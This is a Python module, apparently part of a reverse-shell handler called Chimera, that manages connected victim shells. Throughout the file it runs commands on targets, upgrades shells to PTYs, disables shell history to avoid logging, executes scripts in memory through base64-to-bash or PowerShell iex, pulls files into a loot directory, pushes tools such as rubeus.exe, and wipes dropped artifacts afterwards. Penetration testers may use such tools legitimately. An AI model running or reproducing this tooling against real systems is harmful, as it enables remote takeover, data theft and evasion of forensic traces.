"""A single connected shell: the reader thread, synchronous command
capture, PTY upgrade hooks, file transfer and the raw interactive loop.
"""
from __future__ import annotations

import os
import re
import select
import shlex
import signal
import socket
import sys
import termios
import threading
import time
import tty
import uuid
from datetime import datetime
from pathlib import Path

from . import config, ui


def _rand_tag() -> str:
    return uuid.uuid4().hex[:12].upper()


class _Capture:
    """Collects output between a start and end marker for exec_cmd()."""

    def __init__(self, start: bytes, end: bytes) -> None:
        self.start = start
        self.end = end
        self.buf = bytearray()
        self.started = False
        self.done = threading.Event()

    def feed(self, data: bytes) -> None:
        self.buf += data
        if not self.started:
            i = self.buf.find(self.start)
            if i == -1:
                # Keep only a tail long enough to catch a split marker.
                if len(self.buf) > len(self.start):
                    del self.buf[: -len(self.start)]
                return
            self.started = True
            del self.buf[: i + len(self.start)]
        j = self.buf.find(self.end)
        if j != -1:
            del self.buf[j:]
            self.done.set()

    def result(self) -> bytes:
        out = bytes(self.buf)
        # Shells echo "\r\n"; the marker command leaves a leading newline.
        return out.lstrip(b"\r\n")


class Session:
    _counter = 0
    _counter_lock = threading.Lock()

    def __init__(self, sock: socket.socket, peer, manager) -> None:
        with Session._counter_lock:
            Session._counter += 1
            self.id = Session._counter
        self.sock = sock
        self.peer = peer  # (ip, port)
        self.manager = manager
        self.name = ""
        self.created = datetime.now()
        self.os_type = "unix"       # 'unix' | 'windows'
        self.shell = "sh"           # best guess of remote shell
        self.pty = False            # upgraded to a real PTY?
        self.alive = True
        self.attached = False
        self.cwd = ""               # remote working dir (used for transfers)
        self.uploaded: list[str] = []   # remote paths we dropped, for cleanup

        self._capture: _Capture | None = None
        self._cap_lock = threading.Lock()
        self._scrollback = bytearray()
        self._send_lock = threading.Lock()

        opts = getattr(manager, "options", None)
        if getattr(opts, "no_log", False):
            self.logpath = None
            self._log = None
        else:
            logname = f"{self.created:%Y%m%d-%H%M%S}_{peer[0]}_{peer[1]}.log"
            self.logpath = config.LOG_DIR / logname
            self._log = open(self.logpath, "ab", buffering=0)

        self._reader = threading.Thread(target=self._read_loop, daemon=True)
        self._reader.start()

    # ------------------------------------------------------------------ #
    # identity                                                           #
    # ------------------------------------------------------------------ #
    @property
    def label(self) -> str:
        return self.name or f"session-{self.id}"

    def describe(self) -> str:
        flag = "pty" if self.pty else "raw"
        up = "up " if self.alive else "DEAD"
        return (f"{self.id:>3}  {up}  {self.peer[0]}:{self.peer[1]:<5}  "
                f"{self.os_type:<7} {flag:<3}  {self.label}")

    # ------------------------------------------------------------------ #
    # low level io                                                       #
    # ------------------------------------------------------------------ #
    def send(self, data: bytes) -> None:
        if isinstance(data, str):
            data = data.encode()
        with self._send_lock:
            try:
                self.sock.sendall(data)
            except OSError:
                self._die()

    def _die(self) -> None:
        if not self.alive:
            return
        self.alive = False
        try:
            self.sock.close()
        except OSError:
            pass
        cap = self._capture
        if cap:
            cap.done.set()
        self.manager.on_session_death(self)

    def _read_loop(self) -> None:
        while self.alive:
            try:
                data = self.sock.recv(65536)
            except OSError:
                break
            if not data:
                break
            if self._log is not None:
                try:
                    self._log.write(data)
                except OSError:
                    pass
            self._scrollback += data
            if len(self._scrollback) > config.SCROLLBACK:
                del self._scrollback[: -config.SCROLLBACK]
            cap = self._capture
            if cap is not None:
                cap.feed(data)
            elif self.attached:
                try:
                    os.write(1, data)
                except OSError:
                    pass
        self._die()

    # ------------------------------------------------------------------ #
    # synchronous command execution (marker framed)                      #
    # ------------------------------------------------------------------ #
    def exec_cmd(self, cmd: str, timeout: float = 15.0) -> bytes:
        """Run cmd on the target and return its stdout+stderr bytes.

        Uses unique markers so the reader thread can slice the output out
        of the stream without racing on recv(). Safe on raw and PTY shells.
        """
        if not self.alive:
            return b""
        tag = _rand_tag()
        start = f"CHM{tag}BEG".encode()
        end = f"CHM{tag}END".encode()
        if self.os_type == "windows":
            # cmd.exe / powershell both tolerate '&' chaining via cmd.
            line = (f"echo CHM{tag}BEG& {cmd} & echo CHM{tag}END\r\n")
        else:
            # Split the literal marker so a PTY's echo of the typed line
            # does not false-trigger the capture parser.
            line = (f"echo CHM{tag}B''EG; {{ {cmd} ; }} 2>&1; "
                    f"echo CHM{tag}E''ND\n")
        cap = _Capture(start, end)
        with self._cap_lock:
            self._capture = cap
            self.send(line)
            ok = cap.done.wait(timeout)
            self._capture = None
        if not ok:
            ui.warn(f"[{self.label}] command timed out after {timeout}s")
        return cap.result()

    # ------------------------------------------------------------------ #
    # remote working directory                                           #
    # ------------------------------------------------------------------ #
    def refresh_cwd(self) -> str:
        """Ask the target where it is and cache it for transfers."""
        if self.os_type == "windows":
            out = self.exec_cmd("cd", timeout=8)
        else:
            out = self.exec_cmd("pwd", timeout=8)
        lines = [l.strip() for l in out.decode(errors="replace").splitlines()
                 if l.strip()]
        if lines:
            self.cwd = lines[-1]
        return self.cwd

    def cd(self, path: str) -> str:
        """Change the remote directory (persists: same shell)."""
        if self.os_type == "windows":
            self.exec_cmd(f'cd /d "{path}"', timeout=8)
        else:
            self.exec_cmd(f"cd {shlex.quote(path)}", timeout=8)
        return self.refresh_cwd()

    def _is_abs(self, p: str) -> bool:
        if self.os_type == "windows":
            return bool(re.match(r"^[A-Za-z]:[\\/]", p)) or p.startswith("\\")
        return p.startswith("/") or p.startswith("~")

    def resolve_remote(self, path: str) -> str:
        """Turn a user-supplied remote path into an absolute one.

        A bare name like 'rubeus.exe' resolves against the shell's current
        directory, exactly like evil-winrm's upload. Absolute paths pass
        through untouched.
        """
        if self._is_abs(path):
            return path
        base = self.cwd or self.refresh_cwd()
        if not base:
            base = (config.REMOTE_WORKDIR_WIN if self.os_type == "windows"
                    else config.REMOTE_WORKDIR_UNIX)
        sep = "\\" if self.os_type == "windows" else "/"
        return f"{base.rstrip(chr(92) + chr(47))}{sep}{path}"

    # ------------------------------------------------------------------ #
    # background module runner                                           #
    # ------------------------------------------------------------------ #
    def run_background(self, run_cmd: str, label: str,
                       fetch: bool = True, timeout: float = 1800.0) -> Path:
        """Launch a command on the target in the background, redirected to a
        remote file, and (optionally) pull that file down when it finishes.

        This keeps the shell channel free: the tool runs detached on the
        target, and a watcher thread downloads its output once a .done
        sentinel appears. Returns the local log path it will write to.
        """
        wd = self.remote_workdir()
        sep = "\\" if self.os_type == "windows" else "/"
        tag = _rand_tag()[:8]
        out_remote = f"{wd}{sep}{label}_{tag}.out"
        done_remote = out_remote + ".done"
        mod_dir = config.LOG_DIR / "modules"
        mod_dir.mkdir(parents=True, exist_ok=True)
        local_log = mod_dir / f"{label}_{tag}.log"

        if self.os_type == "windows":
            launch = (f'start /b cmd /c "( {run_cmd} ) > {out_remote} 2>&1 '
                      f'& echo done > {done_remote}"')
        else:
            # Redirect the whole job (a group), then drop a .done sentinel.
            # The trailing '&' lives inside a subshell so exec_cmd's own
            # '{ ...; }' wrapper does not form the invalid sequence '& ; }'.
            inner = (f"{{ {run_cmd} ; }} > {out_remote} 2>&1; "
                     f"echo done > {done_remote}")
            launch = f"( nohup sh -c {shlex.quote(inner)} >/dev/null 2>&1 & )"
        self.exec_cmd(launch, timeout=20)
        self.uploaded.extend([out_remote, done_remote])
        if not self.manager.quiet:
            ui.good(f"[{label}] running in background on target "
                    f"-> {out_remote}")

        if fetch:
            threading.Thread(
                target=self._watch_and_fetch,
                args=(out_remote, done_remote, local_log, label, timeout),
                daemon=True).start()
        return local_log

    def _watch_and_fetch(self, out_remote, done_remote, local_log,
                         label, timeout) -> None:
        deadline = time.time() + timeout
        poll = f"[ -f {done_remote} ] && echo YES || echo NO" \
            if self.os_type != "windows" else \
            f'if exist "{done_remote}" (echo YES) else (echo NO)'
        while time.time() < deadline and self.alive:
            time.sleep(6)
            if self._capture is not None or self.attached:
                continue  # stay out of the way of live interaction
            res = self.exec_cmd(poll, timeout=8).decode(errors="replace")
            if "YES" in res:
                break
        if not self.alive:
            return
        data = self.download(out_remote, config.LOG_DIR / "modules")
        if data and not self.manager.quiet:
            ui.good(f"[{label}] finished -> {data}")

    # ------------------------------------------------------------------ #
    # run a script in memory (no file on disk)                           #
    # ------------------------------------------------------------------ #
    def exec_script(self, data: bytes, interpreter: str = "bash",
                    timeout: float = 120.0) -> bytes:
        """Pipe a script into an interpreter on the target without touching
        the target's disk (base64 -> decode -> interpreter stdin)."""
        import base64 as _b64
        b64 = _b64.b64encode(data).decode()
        if self.os_type == "windows":
            # powershell: decode base64 and invoke.
            cmd = (f"powershell -nop -c \"$s=[Text.Encoding]::UTF8."
                   f"GetString([Convert]::FromBase64String('{b64}'));"
                   f"iex $s\"")
        else:
            cmd = f"echo {b64} | base64 -d | {interpreter}"
        return self.exec_cmd(cmd, timeout=timeout)

    # ------------------------------------------------------------------ #
    # PTY upgrade                                                         #
    # ------------------------------------------------------------------ #
    def window_size(self) -> tuple[int, int]:
        try:
            cols, rows = os.get_terminal_size(0)
        except OSError:
            rows, cols = 0, 0
        # A detached / size-less TTY reports 0x0; fall back to a sane default
        # so we never push 'stty rows 0 cols 0' to the target.
        if rows <= 0 or cols <= 0:
            rows, cols = 24, 80
        return rows, cols

    def sync_winsize(self) -> None:
        if self.os_type != "unix" or not self.pty:
            return
        rows, cols = self.window_size()
        self.send(f"stty rows {rows} cols {cols} 2>/dev/null\n")

    def upgrade(self, verbose: bool = True) -> bool:
        """Best-effort upgrade of a raw Unix shell to a full PTY."""
        if self.os_type != "unix":
            if verbose:
                ui.warn("PTY upgrade only applies to Unix shells")
            return False
        if self.pty:
            if verbose:
                ui.info("session already upgraded")
            return True

        which = self.exec_cmd("command -v python3 python python2 script 2>/dev/null",
                              timeout=8).decode(errors="replace")
        rows, cols = self.window_size()
        payload = None
        if "python3" in which:
            payload = "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"
        elif re.search(r"/python\b", which) or "\npython" in ("\n" + which):
            payload = "python -c 'import pty;pty.spawn(\"/bin/bash\")'"
        elif "python2" in which:
            payload = "python2 -c 'import pty;pty.spawn(\"/bin/bash\")'"
        elif "script" in which:
            payload = "script -qc /bin/bash /dev/null"

        if not payload:
            if verbose:
                ui.warn("no python/script on target; staying raw "
                        "(try: manual socat upgrade)")
            return False

        self.send(payload + "\n")
        time.sleep(0.4)
        opts = getattr(self.manager, "options", None)
        hist = "" if getattr(opts, "keep_history", False) else \
            "export HISTFILE=/dev/null; unset HISTFILE 2>/dev/null; "
        # Harden the remote terminal and advertise our window size.
        self.send(
            f"{hist}export TERM=xterm-256color; export SHELL=/bin/bash; "
            f"stty rows {rows} cols {cols} 2>/dev/null\n")
        time.sleep(0.2)
        self.pty = True
        self.shell = "bash"
        if verbose:
            ui.good(f"[{self.label}] upgraded to PTY ({payload.split()[0]})")
        return True

    # ------------------------------------------------------------------ #
    # interactive raw proxy                                              #
    # ------------------------------------------------------------------ #
    def interact(self) -> None:
        if not self.alive:
            ui.err("session is dead")
            return
        if not sys.stdin.isatty():
            ui.err("stdin is not a TTY; use 'exec <id> <cmd>' instead")
            return

        ui.good(f"interacting with {self.label}  "
                f"(detach: Ctrl-])")
        # Replay recent output so the screen is not blank.
        if self._scrollback:
            os.write(1, bytes(self._scrollback[-4096:]))

        old = termios.tcgetattr(0)
        winch_prev = signal.getsignal(signal.SIGWINCH)

        def on_winch(signum, frame):
            self.sync_winsize()

        try:
            tty.setraw(0)
            signal.signal(signal.SIGWINCH, on_winch)
            self.sync_winsize()
            self.attached = True
            self._loop_stdin()
        finally:
            self.attached = False
            termios.tcsetattr(0, termios.TCSADRAIN, old)
            signal.signal(signal.SIGWINCH, winch_prev)
            ui.plain("")
            ui.info(f"detached from {self.label}")

    def _loop_stdin(self) -> None:
        while self.alive:
            r, _, _ = select.select([0], [], [], 0.2)
            if not r:
                continue
            try:
                data = os.read(0, 4096)
            except OSError:
                break
            if not data:
                break
            if config.DETACH_KEY in data:
                pre = data.split(config.DETACH_KEY, 1)[0]
                if pre:
                    self.send(pre)
                break
            self.send(data)

    # ------------------------------------------------------------------ #
    # file transfer                                                      #
    # ------------------------------------------------------------------ #
    def remote_workdir(self) -> str:
        wd = (config.REMOTE_WORKDIR_WIN if self.os_type == "windows"
              else config.REMOTE_WORKDIR_UNIX)
        if self.os_type == "windows":
            self.exec_cmd(f'mkdir "{wd}" 2>nul', timeout=8)
        else:
            self.exec_cmd(f"mkdir -p {wd} 2>/dev/null", timeout=8)
        return wd

    def download(self, remote_path: str, local_dir: Path | None = None) -> Path | None:
        """Pull a file off the target (base64 over the shell channel)."""
        local_dir = local_dir or config.LOOT_DIR
        local_dir.mkdir(parents=True, exist_ok=True)
        if self.os_type == "windows":
            raw = self.exec_cmd(
                f'certutil -encode "{remote_path}" '
                f'%TEMP%\\chm.b64 >nul & type %TEMP%\\chm.b64', timeout=40)
            b64 = b"".join(l for l in raw.splitlines()
                           if b"CERTIFICATE" not in l)
        else:
            b64 = self.exec_cmd(
                f"base64 -w0 {remote_path} 2>/dev/null || base64 {remote_path}",
                timeout=60)
        import base64 as _b64
        try:
            data = _b64.b64decode(b64, validate=False)
        except Exception as exc:  # noqa: BLE001
            ui.err(f"download decode failed: {exc}")
            return None
        if not data:
            ui.err("download returned nothing (missing file / no base64?)")
            return None
        out = local_dir / os.path.basename(remote_path.replace("\\", "/"))
        out.write_bytes(data)
        ui.good(f"downloaded {len(data)} bytes -> {out}")
        return out

    def upload_bytes(self, data: bytes, remote_path: str) -> bool:
        """Push raw bytes to remote_path via chunked base64 (no network)."""
        import base64 as _b64
        b64 = _b64.b64encode(data).decode()
        if self.os_type == "windows":
            self.exec_cmd(f'del "{remote_path}" 2>nul', timeout=8)
        else:
            self.exec_cmd(f"rm -f {remote_path} 2>/dev/null", timeout=8)
        tmp = remote_path + ".b64"
        chunk = 2048
        parts = [b64[i:i + chunk] for i in range(0, len(b64), chunk)] or [""]
        for n, part in enumerate(parts):
            if self.os_type == "windows":
                op = ">" if n == 0 else ">>"
                self.exec_cmd(f'echo {part}{op}"{tmp}"', timeout=20)
            else:
                op = ">" if n == 0 else ">>"
                self.exec_cmd(f"printf %s '{part}' {op}{tmp}", timeout=20)
        if self.os_type == "windows":
            self.exec_cmd(
                f'certutil -decode "{tmp}" "{remote_path}" >nul & del "{tmp}"',
                timeout=30)
        else:
            self.exec_cmd(
                f"base64 -d {tmp} > {remote_path} 2>/dev/null || "
                f"base64 --decode {tmp} > {remote_path}; rm -f {tmp}",
                timeout=30)
            self.exec_cmd(f"chmod +x {remote_path} 2>/dev/null", timeout=8)
        # Verify size.
        if self.os_type == "windows":
            chk = self.exec_cmd(
                f'for %A in ("{remote_path}") do @echo %~zA', timeout=10)
        else:
            chk = self.exec_cmd(
                f"wc -c < {remote_path} 2>/dev/null", timeout=10)
        got = re.search(rb"\d+", chk)
        size = int(got.group()) if got else -1
        if size == len(data):
            if remote_path not in self.uploaded:
                self.uploaded.append(remote_path)
            ui.good(f"uploaded {len(data)} bytes -> {remote_path}")
            return True
        ui.warn(f"upload size mismatch (sent {len(data)}, remote {size}) "
                f"-> {remote_path}")
        return size > 0

    def upload(self, local: str, remote_path: str | None = None) -> bool:
        """Push a local file (or an http(s)/ftp URL) to the target.

        With no remote path the file lands in the shell's *current*
        directory under its own name, like evil-winrm. A relative remote
        path is taken relative to that directory; an absolute one is used
        as given; one ending in a separator is treated as a directory.
        """
        local = str(local)
        if re.match(r"^(https?|ftp)://", local, re.I):
            data, name = self._fetch_url(local)
            if data is None:
                return False
        else:
            lp = Path(local).expanduser()
            if not lp.is_file():
                ui.err(f"no such file: {lp}")
                return False
            data, name = lp.read_bytes(), lp.name

        if remote_path is None:
            remote_path = name
        elif remote_path.endswith(("/", "\\")):
            remote_path = remote_path + name
        remote_path = self.resolve_remote(remote_path)
        return self.upload_bytes(data, remote_path)

    @staticmethod
    def _fetch_url(url: str):
        import urllib.request
        try:
            ui.info(f"fetching {url}")
            req = urllib.request.Request(url, headers={"User-Agent": "chimera"})
            with urllib.request.urlopen(req, timeout=60) as r:  # noqa: S310
                data = r.read()
            name = url.rstrip("/").split("/")[-1] or "download.bin"
            return data, name
        except Exception as exc:  # noqa: BLE001
            ui.err(f"fetch failed: {exc}")
            return None, None

    def cleanup(self) -> int:
        """Remove every file/dir Chimera uploaded or wrote on the target."""
        targets = list(dict.fromkeys(self.uploaded))
        targets.append(config.REMOTE_WORKDIR_WIN if self.os_type == "windows"
                       else config.REMOTE_WORKDIR_UNIX)
        n = 0
        for t in targets:
            if self.os_type == "windows":
                self.exec_cmd(f'del /f /q "{t}" 2>nul & rmdir /s /q "{t}" 2>nul',
                              timeout=10)
            else:
                self.exec_cmd(f"rm -rf {shlex.quote(t)} 2>/dev/null", timeout=10)
            n += 1
        self.uploaded.clear()
        ui.good(f"[{self.label}] cleaned up {n} path(s)")
        return n

    # ------------------------------------------------------------------ #
    def kill(self) -> None:
        self._die()
